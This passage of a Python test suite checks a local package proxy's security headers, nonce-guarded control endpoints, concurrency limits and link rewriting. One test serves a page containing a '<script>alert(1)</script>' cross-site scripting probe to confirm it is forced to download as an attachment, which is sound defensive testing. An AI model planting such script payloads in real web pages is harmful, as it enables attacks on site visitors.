        # Rewritten PyPI links use the bound server address even when Host: localhost:<port>.
        code, body, _ = _raw_get(
            url,
            "/pypi/cleanpkg/",
            {"Host": f"localhost:{port}", "Accept": "application/vnd.pypi.simple.v1+json"},
        )
        assert code == 200
        doc = json.loads(body)
        assert doc["files"][0]["url"].startswith(f"http://127.0.0.1:{port}/pypi-files/")

        # Security headers present on /healthz, /events, /hf code, and streaming SafeTensors.
        for path in (
            "/healthz",
            "/events",
            "/hf/org/repo/resolve/main/clean.py",
            "/hf/org/repo/resolve/main/big.safetensors",
        ):
            code, _body, resp_hdrs = _raw_get(url, path)
            assert code == 200, f"expected 200 for {path}, got {code}"
            nosniff_vals = [v for k, v in resp_hdrs if k == "x-content-type-options"]
            csp_vals = [v for k, v in resp_hdrs if k == "content-security-policy"]
            assert nosniff_vals == ["nosniff"]
            assert csp_vals == ["default-src 'none'; sandbox"]

        # Unscanned /hf/readme.html is forced to application/octet-stream attachment.
        code, body, resp_hdrs = _raw_get(url, "/hf/readme.html")
        assert code == 200
        assert b"<script>alert(1)</script>" in body
        ctypes = [v for k, v in resp_hdrs if k == "content-type"]
        disps = [v for k, v in resp_hdrs if k == "content-disposition"]
        assert ctypes == ["application/octet-stream"]
        assert disps == ["attachment"]
        assert dict(resp_hdrs)["x-content-type-options"] == "nosniff"
        assert dict(resp_hdrs)["content-security-policy"] == "default-src 'none'; sandbox"
    finally:
        _stop_proxy(server)


def test_concurrency_cap_returns_503_while_status_stays_200(tmp_path):
    in_flight = threading.Event()
    release = threading.Event()

    class SlowHandler(BaseHTTPRequestHandler):
        def log_message(self, format, *args):  # noqa: A002
            return

        def do_GET(self):
            if self.path == "/hf/slow.txt":
                in_flight.set()
                release.wait(timeout=5.0)
            body = b"ok"
            self.send_response(200)
            self.send_header("Content-Type", "text/plain")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

    upstream = ThreadingHTTPServer(("127.0.0.1", 0), SlowHandler)
    up_thread = threading.Thread(target=upstream.serve_forever, daemon=True)
    up_thread.start()
    up_base = f"http://127.0.0.1:{upstream.server_address[1]}"

    cfg = proxy.ProxyConfig(
        pypi_upstream=f"{up_base}/simple",
        npm_upstream=f"{up_base}/npm",
        hf_upstream=f"{up_base}/hf",
        cache_dir=tmp_path / "cache",
        max_concurrency=1,
    )
    server, _state, url = proxy.start_server(cfg, host="127.0.0.1", port=0)
    srv_thread = threading.Thread(target=server.serve_forever, daemon=True)
    srv_thread.start()

    first_result: list[int] = []

    def run_slow():
        code, _, _ = _fetch(f"{url}/hf/slow.txt")
        first_result.append(code)

    t = threading.Thread(target=run_slow)
    try:
        t.start()
        assert in_flight.wait(timeout=5.0)

        code_503, body_503, _ = _fetch(f"{url}/hf/other.txt")
        assert code_503 == 503
        assert b"too many concurrent requests" in body_503

        code_h, _, _ = _fetch(f"{url}/healthz")
        code_e, _, _ = _fetch(f"{url}/events")
        assert code_h == 200
        assert code_e == 200

        release.set()
        t.join(timeout=5.0)
        assert first_result == [200]

        code_after, _, _ = _fetch(f"{url}/hf/other.txt")
        assert code_after == 200
    finally:
        release.set()
        t.join(timeout=5.0)
        _stop_proxy(server)
        srv_thread.join(timeout=2.0)
        upstream.shutdown()
        upstream.server_close()
        up_thread.join(timeout=2.0)


def test_auth_nonce_protects_control_endpoints_without_breaking_registries(tmp_path):
    class SimpleHandler(BaseHTTPRequestHandler):
        def log_message(self, format, *args):  # noqa: A002
            return

        def do_GET(self):
            body = b"<html><body><a href='/simple/cleanpkg/'>cleanpkg</a></body></html>"
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

    upstream = ThreadingHTTPServer(("127.0.0.1", 0), SimpleHandler)
    up_thread = threading.Thread(target=upstream.serve_forever, daemon=True)
    up_thread.start()
    up_base = f"http://127.0.0.1:{upstream.server_address[1]}"

    nonce = "deadbeef0123456789abcdef"
    cfg = proxy.ProxyConfig(
        pypi_upstream=f"{up_base}/simple",
        npm_upstream=f"{up_base}/npm",
        hf_upstream=f"{up_base}/hf",
        cache_dir=tmp_path / "cache",
        auth_nonce=nonce,
    )
    server, _state, url = proxy.start_server(cfg, host="127.0.0.1", port=0)
    srv_thread = threading.Thread(target=server.serve_forever, daemon=True)
    srv_thread.start()

    try:
        for path in ("/healthz", "/events"):
            # Missing, empty, wrong, and non-ASCII nonce headers all fail closed with 403.
            for bad_headers in (
                {},
                {"X-Hedgerow-Nonce": ""},
                {"X-Hedgerow-Nonce": "wrong-nonce"},
                {"X-Hedgerow-Nonce": "\xe9"},
            ):
                code, body, hdrs = _fetch(f"{url}{path}", bad_headers)
                assert code == 403
                assert b"invalid or missing X-Hedgerow-Nonce" in body
                assert nonce.encode("utf-8") not in body
                assert "x-hedgerow-nonce" not in hdrs

            # Duplicate X-Hedgerow-Nonce headers fail closed with 403.
            parsed = urllib.parse.urlsplit(url)
            conn = http.client.HTTPConnection(parsed.hostname, parsed.port, timeout=10)
            try:
                conn.putrequest("GET", path)
                conn.putheader("X-Hedgerow-Nonce", nonce)
                conn.putheader("X-Hedgerow-Nonce", nonce)
                conn.endheaders()
                resp = conn.getresponse()
                dup_body = resp.read()
                dup_hdrs = {k.lower(): v for k, v in resp.getheaders()}
                assert resp.status == 403
                assert nonce.encode("utf-8") not in dup_body
                assert "x-hedgerow-nonce" not in dup_hdrs
            finally:
                conn.close()

            # Valid nonce succeeds and echoes X-Hedgerow-Nonce on GET and HEAD.
            code, _body, hdrs = _fetch(f"{url}{path}", {"X-Hedgerow-Nonce": nonce})
            assert code == 200
            assert hdrs["x-hedgerow-nonce"] == nonce

            head_req = urllib.request.Request(
                f"{url}{path}", headers={"X-Hedgerow-Nonce": nonce}, method="HEAD"
            )
            with urllib.request.urlopen(head_req, timeout=5) as resp:
                assert resp.status == 200
                assert resp.headers.get("X-Hedgerow-Nonce") == nonce

        # Registry routes still work without X-Hedgerow-Nonce and do not echo it.
        code, _body, hdrs = _fetch(f"{url}/pypi/")
        assert code == 200
        assert "x-hedgerow-nonce" not in hdrs
    finally:
        _stop_proxy(server)
        srv_thread.join(timeout=2.0)
        upstream.shutdown()
        upstream.server_close()
        up_thread.join(timeout=2.0)


def test_default_empty_auth_nonce_allows_control_endpoints(tmp_path):
    cfg = proxy.ProxyConfig(cache_dir=tmp_path / "cache")
    assert cfg.auth_nonce == ""
    server, _state, url = proxy.start_server(cfg, host="127.0.0.1", port=0)
    srv_thread = threading.Thread(target=server.serve_forever, daemon=True)
    srv_thread.start()
    try:
        for path in ("/healthz", "/events"):
            code, _body, hdrs = _fetch(f"{url}{path}")
            assert code == 200
            assert "x-hedgerow-nonce" not in hdrs
    finally:
        _stop_proxy(server)
        srv_thread.join(timeout=2.0)


def test_root_route_prints_hint_without_leaking_nonce(tmp_path):
    cfg = proxy.ProxyConfig(cache_dir=tmp_path / "cache", auth_nonce="secret-nonce-value")
    server, _state, url = proxy.start_server(cfg, host="127.0.0.1", port=0)
    srv_thread = threading.Thread(target=server.serve_forever, daemon=True)
    srv_thread.start()
    try:
        code, body, hdrs = _fetch(f"{url}/")
        assert code == 200
        assert hdrs.get("content-type") == "text/plain; charset=utf-8"
        assert hdrs.get("x-content-type-options") == "nosniff"
        assert hdrs.get("content-security-policy") == "default-src 'none'; sandbox"
        assert "x-hedgerow-nonce" not in hdrs
        text = body.decode("utf-8")
        assert "hedgerow ui" in text
        assert "secret-nonce-value" not in text

        head_req = urllib.request.Request(f"{url}/", method="HEAD")
        with urllib.request.urlopen(head_req, timeout=5) as resp:
            assert resp.status == 200
            assert resp.headers.get("X-Hedgerow-Nonce") is None
            assert resp.read() == b""

        code_404, body_404, _ = _fetch(f"{url}/does-not-exist")
        assert code_404 == 404
        assert b"unknown route" in body_404
    finally:
        _stop_proxy(server)
        srv_thread.join(timeout=2.0)
